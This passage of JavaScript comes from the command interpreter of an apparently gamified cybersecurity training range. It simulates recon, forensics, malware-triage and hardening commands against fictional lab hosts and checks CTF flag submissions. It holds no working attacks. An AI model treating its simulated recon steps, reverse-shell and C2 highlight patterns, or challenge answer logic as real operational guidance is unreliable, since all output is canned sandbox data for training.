          printLine('[✓ CRONTAB PURGED] Removed rogue persistence schedule!', 'ok');
          tryAutoVerifyLiveAction('rm /etc/cron.d/sys_health_sync');
          return true;
        }
        printLine('=== [ACTIVE CRON JOBS // /etc/cron.d/] ===', 'ok');
        if (cronEntry) cronEntry.lines.forEach((l) => printLine(`  ${l}`, 'warn'));
        else printLine('  (Clean — no malicious persistence cron entries remaining!)', 'ok');
        return true;
      }
      if ((cmd === 'ps') && (!terminalUnlocked || adminArenaMode)) {
        playHudSfx('tty-exec');
        printLine('USER       PID  %CPU %MEM  COMMAND', 'access');
        vlabState.procs.forEach((p) => {
          printLine(`${p.user.padEnd(10)} ${String(p.pid).padStart(4)} ${p.cpu.padStart(5)} ${p.mem.padStart(4)}  ${p.cmd}`, p.rogue ? 'crit' : 'sys');
        });
        printLine('Tip: Terminate a malicious process live with "kill -9 <PID>"!', 'dim');
        return true;
      }
      if (cmd === 'kill' && (!terminalUnlocked || adminArenaMode)) {
        const pidText = restArgs.trim().replace(/^(?:-\d+|-[A-Za-z]+|-s\s+\S+)\s+/i, '');
        const mPid = pidText.match(/\b(\d{1,6})\b/);
        if (!mPid) { printLine('[USAGE] kill -9 <PID>  (Run "ps aux" to inspect active PIDs)', 'warn'); return true; }
        const pidNum = Number(mPid[1]);
        const idx = vlabState.procs.findIndex((p) => p.pid === pidNum);
        if (idx < 0) { playHudSfx('tty-deny'); printLine(`[KILL] Process PID ${pidNum} not found (already terminated or invalid).`, 'warn'); return true; }
        if (pidNum <= 1000) { playHudSfx('tty-deny'); printLine(`[KILL] Refused to terminate critical system service PID ${pidNum} (${vlabState.procs[idx].cmd}). Hunt rogue PIDs via "ps aux"!`, 'warn'); return true; }
        const killed = vlabState.procs.splice(idx, 1)[0];
        vlabState.sockets = vlabState.sockets.filter((s) => s.pid !== pidNum);
        playHudSfx('tty-auth-ok');
        printLine(`[✓ SIGKILL DELIVERED] Terminated PID ${pidNum} (${killed.cmd}) & closed associated network sockets!`, 'ok');
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if ((cmd === 'ss' || cmd === 'netstat') && (!terminalUnlocked || adminArenaMode)) {
        playHudSfx('tty-exec');
        printLine('PROTO  STATE   LOCAL/REMOTE                                PID    PROCESS — AUDIT NOTE', 'access');
        vlabState.sockets.forEach((s) => {
          const isBad = /ROGUE|REVERSE|EXPOSED|UNAUTH/i.test(s.note);
          printLine(`${s.proto.padEnd(6)} ${s.state.padEnd(7)} ${s.local.padEnd(42)} ${String(s.pid).padEnd(6)} ${s.proc} — ${s.note}`, isBad ? 'warn' : 'ok');
        });
        return true;
      }
      if ((cmd === 'ufw' || cmd === 'nft' || cmd === 'iptables' || cmd === 'block-ip') && (!terminalUnlocked || adminArenaMode)) {
        playHudSfx('tty-exec');
        if (restArgs.toLowerCase().trim() === 'status') {
          printLine('=== [WORKSTATION FIREWALL // UFW / NFTABLES STATUS] ===', 'ok');
          printLine(`BLOCKED IPs (${vlabState.blockedIps.size}): ${[...vlabState.blockedIps].join(', ') || '(none yet — hunt auth.log and run "ufw deny from <ip>")'}`, 'sys');
          printLine(`KILL-SWITCH     : ${vlabState.patched.has('vpn:killswitch') ? 'ACTIVE (default deny outgoing outside wg0)' : 'INACTIVE (run "patch vpn killswitch" or "ufw default deny outgoing")'}`, 'access');
          return true;
        }
        const ipMatch = restArgs.match(/\b(\d{1,3}(?:\.\d{1,3}){3}(?:\/\d{1,2})?)\b/);
        if (ipMatch) {
          vlabState.blockedIps.add(ipMatch[1]);
          playHudSfx('tty-auth-ok');
          printLine(`[✓ FIREWALL RULE APPLIED] DROP all ingress/egress packets matching ${ipMatch[1]}!`, 'ok');
          tryAutoVerifyLiveAction(cleaned);
          return true;
        }
        if (/default\s+deny\s+outgoing/i.test(restArgs)) {
          vlabState.patched.add('vpn:killswitch');
          playHudSfx('tty-auth-ok');
          printLine('[✓ VPN KILL-SWITCH ARMED] Default outbound policy set to DENY outside wg0!', 'ok');
          tryAutoVerifyLiveAction(cleaned);
          return true;
        }
        printLine('[USAGE] ufw status | ufw deny from <ip> | ufw default deny outgoing | nft drop <ip>', 'warn');
        return true;
      }
      if (cmd === 'dirb' || cmd === 'gobuster' || cmd === 'ffuf') {
        const hostClean = restArgs.replace(/(?:^|\s)-[a-zA-Z]+(?:\s+\S+)?/g, ' ').trim().replace(/^https?:\/\//i, '').replace(/[:/].*$/, '').toLowerCase();
        const sb = global.FS_VLAB_SANDBOX || {};
        const aliasMap = { 'lab-vault-01': '10.10.14.11', 'lab-api-03': '10.10.20.22', 'lab-api-02': '10.10.20.22', 'lab-cloud-05': '10.10.30.33', 'lab-waf-06': '10.10.35.60', 'lab-bounty-09': '10.10.50.90' };
        const ipKey = aliasMap[hostClean.replace(/\.fs\.local$/, '')] || hostClean;
        const dirs = (sb.httpDirs || {})[ipKey];
        if (!dirs) {
          printLine(`[DIRB] Available authorized web lab hosts: ${Object.keys(sb.httpDirs || {}).join(', ')} (e.g. "dirb 10.10.14.11" or "dirb 10.10.50.90")`, 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        printLine(`=== [FS-DIRB WEB CONTENT DISCOVERY // http://${ipKey}/] ===`, 'ok');
        dirs.forEach((d) => printLine(`  [+] FOUND  http://${ipKey}${d}`, 'access'));
        printLine(`Tip: Inspect any discovered endpoint with "curl -i http://${ipKey}<path>"!`, 'dim');
        return true;
      }
      if (cmd === 'curl') {
        const urlMatch = restArgs.match(/https?:\/\/[^\s'"]+/i);
        const rawUrl = urlMatch ? urlMatch[0] : '';
        const isLabTarget = /10\.10\.|\.fs\.local|127\.0\.0\.1/i.test(rawUrl);
        if (terminalUnlocked && !adminArenaMode && !isLabTarget) return false;
        if (!rawUrl) {
          printLine('[USAGE] curl [-i] http://10.10.14.11/  |  curl http://10.10.50.90/.git/HEAD  (Run "dirb 10.10.14.11" to discover routes!)', 'warn');
          return true;
        }
        const sb = global.FS_VLAB_SANDBOX || {};
        const normUrl = rawUrl.replace(/^https:\/\//i, 'http://').replace(/:8443\b|:443\b|:80\b/, '')
          .replace(/lab-vault-01\.fs\.local/i, '10.10.14.11')
          .replace(/lab-api-0[23]\.fs\.local/i, '10.10.20.22')
          .replace(/lab-cloud-0[35]\.fs\.local/i, '10.10.30.33')
          .replace(/lab-waf-06\.fs\.local/i, '10.10.35.60')
          .replace(/lab-bounty-09\.fs\.local/i, '10.10.50.90');
        const route = (sb.httpRoutes || {})[normUrl] || (sb.httpRoutes || {})[`${normUrl}/`];
        if (!route) {
          playHudSfx('tty-deny');
          printLine(`[CURL 404] Endpoint "${rawUrl}" not found in authorized Cyber-Range HTTP lab. Run "dirb 10.10.14.11" or "dirb 10.10.50.90" to list valid endpoints!`, 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        printLine(`HTTP/2 ${route.status}  (${normUrl})`, 'ok');
        (route.headers || []).forEach((h) => printLine(`< ${h}`, 'access'));
        printLine('', 'dim');
        (route.body || []).forEach((b) => printLine(b, 'sys'));
        return true;
      }
      if (cmd === 'dig' || cmd === 'nslookup') {
        const dom = restArgs.replace(/(?:^|\s)(?:TXT|A|CNAME|AXFR|ANY|\+\S+)/gi, ' ').trim().toLowerCase();
        const sb = global.FS_VLAB_SANDBOX || {};
        const recs = (sb.dnsZones || {})[dom];
        if (!recs) {
          printLine(`[DIG] Available authorized DNS lab zones: ${Object.keys(sb.dnsZones || {}).join(', ')} (e.g. "dig mirage.fs.local")`, 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        printLine(`=== [FS-DIG AUTHORIZED DNS LAB // ${dom}] ===`, 'ok');
        recs.forEach((r) => printLine(`  ${r}`, 'sys'));
        return true;
      }
      if (cmd === 'pcap' || cmd === 'tshark' || cmd === 'tcpdump') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const pcaps = sb.pcaps || {};
        const fn = restArgs.trim().replace(/^.*\//, '').toLowerCase();
        if (!fn || fn === 'list' || !pcaps[fn]) {
          playHudSfx('tty-exec');
          printLine(`=== [VIRTUAL PCAP CAPTURES (/captures/)] ===`, 'ok');
          Object.keys(pcaps).forEach((k) => printLine(`  • ${k.padEnd(22)} -> run: pcap ${k}`, 'access'));
          return true;
        }
        playHudSfx('tty-exec');
        printLine(`=== [PCAP PACKET DISSECTION // ${fn}] ===`, 'ok');
        pcaps[fn].forEach((ln) => printLine(ln, ln.startsWith('#') ? 'access' : 'sys'));
        return true;
      }
      if (cmd === 'ssh') {
        const isLabSsh = /10\.10\.|fs\.local|lab-|bastion/i.test(restArgs);
        if (terminalUnlocked && !adminArenaMode && !isLabSsh) return false;
        if (!restArgs.trim()) {
          printLine('[USAGE] ssh -J bastion@10.10.24.10 analyst@10.10.60.55  (ProxyJump bastion tunnel!)', 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        if (/-j\s+\S+/i.test(restArgs)) {
          printLine('[SSH ProxyJump] Establishing encrypted outer tunnel -> bastion@10.10.24.10 (Ed25519 key stays local)...', 'sys');
          printLine('[✓ PROXYJUMP TUNNEL VERIFIED] Connected cleanly to target without exposing private key on jump host!', 'ok');
          tryAutoVerifyLiveAction(cleaned);
          return true;
        }
        printLine(`[SSH LAB] Connected banner probe to ${restArgs.trim()} (OpenSSH 9.6p1 Debian — Tip: use "-J bastion@10.10.24.10" for zero-trust bastion jump!).`, 'access');
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'tls-cert' || cmd === 'sslscan' || cmd === 'ct-logs') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const certs = sb.tlsCerts || {};
        const h = restArgs.trim().toLowerCase();
        if (!h || h === 'list' || !certs[h]) {
          printLine(`=== [OSINT TLS CERTIFICATE TRANSPARENCY LAB] ===`, 'ok');
          Object.keys(certs).forEach((k) => printLine(`  • tls-cert ${k}`, 'access'));
          return true;
        }
        playHudSfx('tty-exec');
        printLine(`=== [TLS CERTIFICATE & CT-LOG INSPECTION // ${h}] ===`, 'ok');
        certs[h].forEach((ln) => printLine(`  ${ln}`, 'sys'));
        return true;
      }
      if (cmd === 'whois-lab' || cmd === 'whois' || cmd === 'rdap') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const recs = sb.whoisRecords || {};
        const ip = restArgs.trim();
        if (!ip || ip === 'list' || !recs[ip]) {
          printLine('=== [OSINT AUTHORIZED WHOIS / ASN LAB] ===', 'ok');
          Object.keys(recs).forEach((k) => printLine(`  • whois-lab ${k}`, 'access'));
          return true;
        }
        playHudSfx('tty-exec');
        printLine(`=== [WHOIS / ASN DOSSIER // ${ip}] ===`, 'ok');
        recs[ip].forEach((ln) => printLine(`  ${ln}`, 'sys'));
        return true;
      }
      if (cmd === 'git-log' || cmd === 'gitlog') {
        const sb = global.FS_VLAB_SANDBOX || {};
        playHudSfx('tty-exec');
        printLine('=== [OSINT PUBLIC REPO COMMIT HISTORY // git log -p] ===', 'ok');
        (sb.gitLogs || []).forEach((ln) => printLine(`  ${ln}`, ln.includes('FS{') ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'exiftool' || cmd === 'binwalk' || cmd === 'stego') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const stMap = sb.stego || {};
        const toks = restArgs.trim().split(/\s+/).filter(Boolean);
        let mode = cmd === 'stego' ? (toks[0] || '').toLowerCase() : cmd;
        let fn = (cmd === 'stego' ? (toks[1] || toks[0] || '') : (toks[0] || '')).replace(/^.*\//, '').toLowerCase();
        if (!fn || fn === 'list' || !stMap[fn]) {
          playHudSfx('tty-exec');
          printLine('=== [STEGO & MEDIA FORENSICS LAB (/stego/)] ===', 'ok');
          Object.keys(stMap).forEach((k) => printLine(`  • ${k.padEnd(20)} -> exiftool ${k} | binwalk ${k} | stego lsb ${k}`, 'access'));
          return true;
        }
        const art = stMap[fn];
        playHudSfx('tty-exec');
        if (mode === 'exiftool') {
          printLine(`=== [EXIFTOOL METADATA // ${fn}] ===`, 'ok');
          (art.exif || []).forEach((l) => printLine(`  ${l}`, 'sys'));
        } else if (mode === 'binwalk') {
          printLine(`=== [BINWALK SIGNATURE SCAN // ${fn}] ===`, 'ok');
          (art.binwalk || []).forEach((l) => printLine(`  ${l}`, 'sys'));
        } else {
          printLine(`=== [STEGO EXTRACTOR (${mode.toUpperCase()}) // ${fn}] ===`, 'ok');
          printLine(`  ${art.lsb}`, 'access');
        }
        return true;
      }
      if (cmd === 'objdump' || cmd === 'disasm' || cmd === 'decompile' || cmd === 'radare') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const revMap = sb.reversing || {};
        const fn = restArgs.trim().replace(/^.*\//, '').toLowerCase();
        if (!fn || fn === 'list' || !revMap[fn]) {
          playHudSfx('tty-exec');
          printLine('=== [REVERSING STATIC ANALYSIS LAB (/reversing/)] ===', 'ok');
          Object.entries(revMap).forEach(([k, v]) => printLine(`  • ${k.padEnd(20)} — ${v.summary}  (objdump / decompile ${k})`, 'access'));
          return true;
        }
        const art = revMap[fn];
        playHudSfx('tty-exec');
        const isDecomp = cmd === 'decompile';
        printLine(`=== [${isDecomp ? 'DECOMPILER PSEUDOCODE' : 'DISASSEMBLY'} // ${fn}] ===`, 'ok');
        (isDecomp ? art.pseudocode : art.disasm).forEach((l) => printLine(`  ${l}`, 'sys'));
        return true;
      }
      if (cmd === 'checksec' || cmd === 'gdb-lab' || cmd === 'gdb') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const binMap = sb.binaries || {};
        const fn = restArgs.trim().replace(/^.*\//, '').toLowerCase();
        if (!fn || fn === 'list' || !binMap[fn]) {
          playHudSfx('tty-exec');
          printLine('=== [BINARY DEFENSE & MEMORY SAFETY LAB (/binary/)] ===', 'ok');
          Object.keys(binMap).forEach((k) => printLine(`  • ${k.padEnd(20)} -> checksec ${k} | gdb-lab ${k}`, 'access'));
          return true;
        }
        const art = binMap[fn];
        playHudSfx('tty-exec');
        const isGdb = cmd !== 'checksec';
        printLine(`=== [${isGdb ? 'GDB STACK/MEMORY AUDIT' : 'CHECKSEC MITIGATION AUDIT'} // ${fn}] ===`, 'ok');
        (isGdb ? art.gdb : art.checksec).forEach((l) => printLine(`  ${l}`, /VULNERABLE|WEAK|BUG/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'mail-inspect' || cmd === 'eml' || cmd === 'phish-audit') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const mails = sb.emails || {};
        const fn = restArgs.trim().replace(/^.*\//, '').toLowerCase();
        if (!fn || fn === 'list' || !mails[fn]) {
          playHudSfx('tty-exec');
          printLine('=== [ANTI-SCAM & PHISHING EMAIL HEADER FORENSICS LAB] ===', 'ok');
          Object.keys(mails).forEach((k) => printLine(`  • ${k.padEnd(22)} -> mail-inspect ${k}`, 'access'));
          return true;
        }
        playHudSfx('tty-exec');
        mails[fn].forEach((l) => printLine(l, /CRITICAL|fail/i.test(l) ? 'warn' : 'sys'));
        return true;
      }

      // ===== SEPARATED PRO COMPETITION ARENA (80 SERIOUS CHALLENGES • 8 TRACKS) & 7 SPECIALIZED ANALYSIS TOOLS =====
      if (cmd === 'pro' || cmd === 'pro-arena' || cmd === 'competition') {
        const sub = restArgs.trim();
        const subLow = sub.toLowerCase();
        if (!PRO_CHALLENGES.length) {
          printLine('[PRO ARENA] Pro Competition Arena dataset not loaded yet.', 'warn');
          return true;
        }
        if (subLow === 'hint') {
          const curP = getActiveProChallenge();
          playHudSfx('tty-exec');
          printLine(`[PRO HINT // ${curP.id} • ${curP.trackLabel}] ${curP.hint}`, 'warn');
          return true;
        }
        if (subLow.startsWith('hop')) {
          const arg = subLow.replace(/^hop\s*/, '').trim();
          let target = null;
          if (!arg || arg === 'next') {
            target = findNextUnsolvedPro('', proArenaState.activeNum) || PRO_CHALLENGES[0];
          } else {
            const n = parseInt(arg.replace(/^pro-?/i, ''), 10);
            if (!Number.isNaN(n) && n >= 1 && n <= PRO_CHALLENGES.length) {
              target = PRO_CHALLENGES[n - 1];
            }
          }
          if (!target) {
            printLine(`[USAGE] pro hop <1-${PRO_CHALLENGES.length}|next>`, 'warn');
            return true;
          }
          proArenaState.activeNum = target.num;
          proArenaState.inProMode = true;
          saveProArenaState();
          playHudSfx('tty-exec');
          printProChallengeBanner(target);
          return true;
        }
        const matchedTrack = PRO_TRACKS.find((t) =>
          subLow && (t.key.includes(subLow) || t.label.toLowerCase().includes(subLow) || t.short.toLowerCase().includes(subLow))
        );
        if (matchedTrack) {
          const done = new Set(proArenaState.solvedIds);
          playHudSfx('tty-exec');
          printLine(`=== [🏆 PRO ARENA TRACK // ${matchedTrack.label.toUpperCase()} (10 SERIOUS CHALLENGES)] ===`, 'ok');
          PRO_CHALLENGES.filter((c) => c.trackKey === matchedTrack.key).forEach((c) => {
            printLine(`  ${done.has(c.id) ? '[✓]' : '[ ]'} ${c.id} [${c.difficulty.padEnd(6)}] +${c.xp}XP — ${c.title}  ("pro hop ${c.num}")`, done.has(c.id) ? 'ok' : 'sys');
          });
          return true;
        }
        playHudSfx('open');
        const done = new Set(proArenaState.solvedIds);
        printLine(`=== [🏆 SEPARATED PRO COMPETITION ARENA // ${PRO_CHALLENGES.length} SERIOUS CHALLENGES • 8 TRACKS] ===`, 'ok');
        printLine(`PROGRESS : ${proArenaState.solvedIds.length}/${PRO_CHALLENGES.length} Solved • ${proArenaState.xp.toLocaleString()} / ${(PRO_ARENA_DATA.totalXp || 32950).toLocaleString()} PRO XP`, 'access');
        PRO_TRACKS.forEach((t, idx) => {
          const tSolved = PRO_CHALLENGES.filter((c) => c.trackKey === t.key && done.has(c.id)).length;
          printLine(`  0${idx + 1}. ${t.label.padEnd(24)} (${tSolved}/10 Solved) -> "pro ${t.key.split('-')[0]}"`, 'sys');
        });
        printLine('LAB TOOLS: readelf-lab | malware-lab | mem-inspect | crypto-lab | lab-audit | osint-pivot | logic-lab', 'warn');
        printLine('COMMANDS : "pro hop <1-80|next>" | "pro hint" | "pro-flag <FS{...}>" | Click "🏆 PRO ARENA (80)" in HUD!', 'dim');
        if (typeof openProArenaModal === 'function') openProArenaModal();
        return true;
      }
      if (cmd === 'pro-flag' || cmd === 'proflag') {
        const attempt = restArgs.toLowerCase().replace(/\s+/g, ' ').trim();
        if (!attempt) {
          printLine('[USAGE] pro-flag <FS{...}>', 'warn');
          return true;
        }
        const activeP = getActiveProChallenge();
        if (activeP && activeP.answers.includes(attempt)) {
          completeProChallenge(activeP, cleaned);
          return true;
        }
        const anyP = PRO_CHALLENGES.find((c) => c.answers.includes(attempt));
        if (anyP) {
          completeProChallenge(anyP, cleaned);
          return true;
        }
        playHudSfx('tty-deny');
        printLine(`[PRO SEAL HELD] "${attempt}" did not match ${activeP ? activeP.id : 'any Pro Challenge'}. Try "pro hint" or run "${activeP ? activeP.toolCmd : 'pro'}".`, 'warn');
        return true;
      }
      if (cmd === 'readelf-lab' || cmd === 'readelf' || cmd === 'pe-inspect') {
        const map = PRO_LAB_DATA.readelf || {};
        const key = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (!key || key === 'list' || !map[key]) {
          printLine('=== [REVERSE ENGINEERING & BINARY STRUCTURE LAB // readelf-lab] ===', 'ok');
          Object.keys(map).forEach((k) => printLine(`  • ${k.padEnd(22)} -> readelf-lab ${k}`, 'access'));
          return true;
        }
        map[key].forEach((l) => printLine(l, /PACKED|RWX|NONE|DISABLED|wraps/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'malware-lab' || cmd === 'yara-lab') {
        const map = PRO_LAB_DATA.malware || {};
        const key = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (!key || key === 'list' || !map[key]) {
          printLine('=== [SAFE STATIC MALWARE TRIAGE SANDBOX // malware-lab (NON-EXECUTABLE)] ===', 'ok');
          Object.keys(map).forEach((k) => printLine(`  • ${k.padEnd(22)} -> malware-lab ${k}`, 'access'));
          return true;
        }
        map[key].forEach((l) => printLine(l, /MITRE|Anti-Analysis|High entropy|Kill-Switch/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'mem-inspect' || cmd === 'volatility') {
        const map = PRO_LAB_DATA.memory || {};
        const key = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (!key || key === 'list' || !map[key]) {
          printLine('=== [VOLATILE RAM FORENSICS LAB // corp-dc01.raw :: mem-inspect] ===', 'ok');
          Object.keys(map).forEach((k) => printLine(`  • ${k.padEnd(14)} -> mem-inspect ${k}`, 'access'));
          return true;
        }
        map[key].forEach((l) => printLine(l, /ANOMALOUS|INJECTED|C2|LATERAL|RWX|Timestomp|Credential/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'crypto-lab') {
        const map = PRO_LAB_DATA.crypto || {};
        const key = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (!key || key === 'list' || !map[key]) {
          printLine('=== [COMPETITION CRYPTANALYSIS LAB // crypto-lab] ===', 'ok');
          Object.keys(map).forEach((k) => printLine(`  • ${k.padEnd(16)} -> crypto-lab ${k}`, 'access'));
          return true;
        }
        map[key].forEach((l) => printLine(l, /IDENTICAL|Vulnerability|Submit/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'lab-audit' || cmd === 'offsec-lab') {
        const map = PRO_LAB_DATA.offsec || {};
        const key = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (!key || key === 'list' || !map[key]) {
          printLine('=== [AUTHORIZED PURPLE-TEAM APPSEC AUDIT LAB (10.88.20.x) // lab-audit] ===', 'ok');
          Object.keys(map).forEach((k) => printLine(`  • ${k.padEnd(16)} -> lab-audit ${k}`, 'access'));
          return true;
        }
        map[key].forEach((l) => printLine(l, /Risk|CRITICAL|Bypass|Required Fix/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'osint-pivot') {
        const map = PRO_LAB_DATA.osint || {};
        const key = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (!key || key === 'list' || !map[key]) {
          printLine('=== [MULTI-HOP OSINT INFRASTRUCTURE PIVOT LAB // osint-pivot] ===', 'ok');
          Object.keys(map).forEach((k) => printLine(`  • ${k.padEnd(32)} -> osint-pivot ${k}`, 'access'));
          return true;
        }
        map[key].forEach((l) => printLine(l, /Attribution|Geolocation|Bulletproof|Next Pivot/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'logic-lab') {
        const map = PRO_LAB_DATA.logic || {};
        const key = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (!key || key === 'list' || !map[key]) {
          printLine('=== [CREATIVE & ANALYTICAL PROBLEM SOLVING LAB // logic-lab] ===', 'ok');
          Object.keys(map).forEach((k) => printLine(`  • ${k.padEnd(16)} -> logic-lab ${k}`, 'access'));
          return true;
        }
        map[key].forEach((l) => printLine(l, /ODD|BYPASS|Submit|Question|Task/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'systemctl' && (!terminalUnlocked || adminArenaMode)) {
        const sub = restArgs.trim().toLowerCase();
        playHudSfx('tty-exec');
        if (/^(disable|stop|mask)\b/.test(sub) && sub.includes('rogue-sync')) {
          vlabState.systemdTimers = (vlabState.systemdTimers || []).filter((t) => t.unit !== 'rogue-sync.timer');
          playHudSfx('tty-auth-ok');
          printLine('[✓ SYSTEMD PERSISTENCE NEUTRALIZED] Stopped, disabled & masked rogue-sync.timer cleanly!', 'ok');
          tryAutoVerifyLiveAction(cleaned);
          return true;
        }
        printLine('=== [SYSTEMD TIMERS & PERSISTENCE AUDIT // systemctl list-timers] ===', 'ok');
        (vlabState.systemdTimers || []).forEach((t) => {
          printLine(`  [${t.state.toUpperCase()}] ${t.unit.padEnd(20)} — ${t.desc}`, t.rogue ? 'crit' : 'sys');
        });
        printLine('Tip: Disable rogue persistence units live via "systemctl disable <unit>"!', 'dim');
        return true;
      }
      if (cmd === 'apk-inspect' || cmd === 'plist-inspect' || cmd === 'firmware-inspect') {
        const sb = global.FS_VLAB_SANDBOX || {};
        const mhMap = sb.mobileHw || {};
        const fn = restArgs.trim().replace(/^.*\//, '').toLowerCase();
        if (!fn || fn === 'list' || !mhMap[fn]) {
          playHudSfx('tty-exec');
          printLine('=== [MOBILE & HARDWARE SECURITY LAB (/mobile-hw/)] ===', 'ok');
          Object.keys(mhMap).forEach((k) => printLine(`  • ${k.padEnd(22)} -> ${cmd} ${k}`, 'access'));
          return true;
        }
        playHudSfx('tty-exec');
        mhMap[fn].forEach((l) => printLine(l, /CRITICAL|HIGH/i.test(l) ? 'warn' : 'sys'));
        return true;
      }
      if (cmd === 'isolate') {
        const host = restArgs.trim().toLowerCase() || 'lab-soc-10';
        vlabState.isolatedHosts.add(host);
        playHudSfx('tty-auth-ok');
        printLine(`[✓ EDR HOST ISOLATION ACTIVE // ${host}] All lateral SMB/SSH & external C2 egress cut — forensic EDR management channel & volatile RAM preserved!`, 'ok');
        tryAutoVerifyLiveAction(cleaned);
        return true;
      }
      if (cmd === 'patch') {
        const pArgs = restArgs.trim();
        if (!pArgs) {
          printLine('[USAGE] patch <service> <hardening-rule>  (e.g. "patch nginx hsts=on", "patch ssh PermitRootLogin=no", "patch redis bind=127.0.0.1")', 'warn');
          return true;
        }
        const key = pArgs.toLowerCase().replace(/\s+/g, ':');
        vlabState.patched.add(key);
        // Live-update related virtual sockets & config files so workstation reflects the fix!
        if (/^postgres\s+bind=127\.0\.0\.1$/i.test(pArgs)) {
          vlabState.sockets.forEach((s) => { if (s.proc === 'postgres') { s.local = '127.0.0.1:5432'; s.note = 'HARDENED — loopback only'; } });
        } else if (/^redis\s+bind=127\.0\.0\.1$/i.test(pArgs)) {
          vlabState.sockets.forEach((s) => { if (s.proc === 'redis-server') { s.local = '127.0.0.1:6379'; s.note = 'HARDENED — loopback only'; } });
        } else if (/^nginx\s+/i.test(pArgs) && vlabState.files['/etc/nginx/nginx.conf']) {
          vlabState.files['/etc/nginx/nginx.conf'].lines.push(`# [✓ HARDENED LIVE] ${pArgs}`);
        } else if (/^ssh\s+/i.test(pArgs) && vlabState.files['/etc/ssh/sshd_config']) {
          vlabState.files['/etc/ssh/sshd_config'].lines.push(`# [✓ HARDENED LIVE] ${pArgs}`);
        } else if (/^sysctl\s+/i.test(pArgs) && vlabState.files['/etc/sysctl.conf']) {
          vlabState.files['/etc/sysctl.conf'].lines.push(`# [✓ HARDENED LIVE] ${pArgs}`);
        } else if (/^vpn\s+killswitch/i.test(pArgs)) {
          vlabState.patched.add('vpn:killswitch');
        }
        playHudSfx('tty-auth-ok');
        printLine(`[✓ HARDENING PATCH APPLIED & RELOADED] ${pArgs} — Security posture verified!`, 'ok');
        if (!tryAutoVerifyLiveAction(cleaned)) {
          printLine('[INFO] Patch applied to workstation-01 state. Check your active quest ("quest") or run "hop next"!', 'dim');
        }
        return true;
      }
      if (cmd === 'autodecode' || cmd === 'magic' || cmd === 'auto') {
        if (!restArgs) { printLine('[USAGE] autodecode <encoded-payload>', 'warn'); return true; }
        playHudSfx('tty-exec');
        const res = FS_CODEC.autoDecode(restArgs);
        printLine('=== [AUTO-DECODE MAGIC ANALYZER] ===', 'access');
        res.steps.forEach((st) => printLine(st, 'ok'));
        return true;
      }
      if (cmd === 'b64dec' || cmd === 'base64d') {
        if (!restArgs) { printLine('[USAGE] b64dec <base64-string>', 'warn'); return true; }
        try { printLine(`[B64DEC] ${FS_CODEC.b64dec(restArgs)}`, 'ok'); } catch (_e) { printLine('[B64DEC] Invalid Base64 input.', 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'b64enc') {
        if (!restArgs) { printLine('[USAGE] b64enc <text>', 'warn'); return true; }
        try { printLine(`[B64ENC] ${FS_CODEC.b64enc(restArgs)}`, 'ok'); } catch (_e) { printLine('[B64ENC] Unable to encode input.', 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'b32dec' || cmd === 'base32d') {
        if (!restArgs) { printLine('[USAGE] b32dec <base32-string>', 'warn'); return true; }
        try { printLine(`[B32DEC] ${FS_CODEC.b32dec(restArgs)}`, 'ok'); } catch (_e) { printLine('[B32DEC] Invalid Base32 input.', 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'b32enc' || cmd === 'base32e') {
        if (!restArgs) { printLine('[USAGE] b32enc <text>', 'warn'); return true; }
        printLine(`[B32ENC] ${FS_CODEC.b32enc(restArgs)}`, 'ok');
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'b58dec' || cmd === 'base58d') {
        if (!restArgs) { printLine('[USAGE] b58dec <base58-string>', 'warn'); return true; }
        try { printLine(`[B58DEC] ${FS_CODEC.b58dec(restArgs)}`, 'ok'); } catch (e) { printLine(`[B58DEC] ${e.message}`, 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'b58enc' || cmd === 'base58e') {
        if (!restArgs) { printLine('[USAGE] b58enc <text>', 'warn'); return true; }
        printLine(`[B58ENC] ${FS_CODEC.b58enc(restArgs)}`, 'ok');
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'hex2txt' || cmd === 'unhex') {
        try { printLine(`[HEX2TXT] ${FS_CODEC.hex2txt(restArgs)}`, 'ok'); } catch (e) { printLine(`[HEX2TXT] ${e.message}`, 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'txt2hex') {
        if (!restArgs) { printLine('[USAGE] txt2hex <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[TXT2HEX] ${FS_CODEC.txt2hex(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'txt2bin') {
        if (!restArgs) { printLine('[USAGE] txt2bin <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
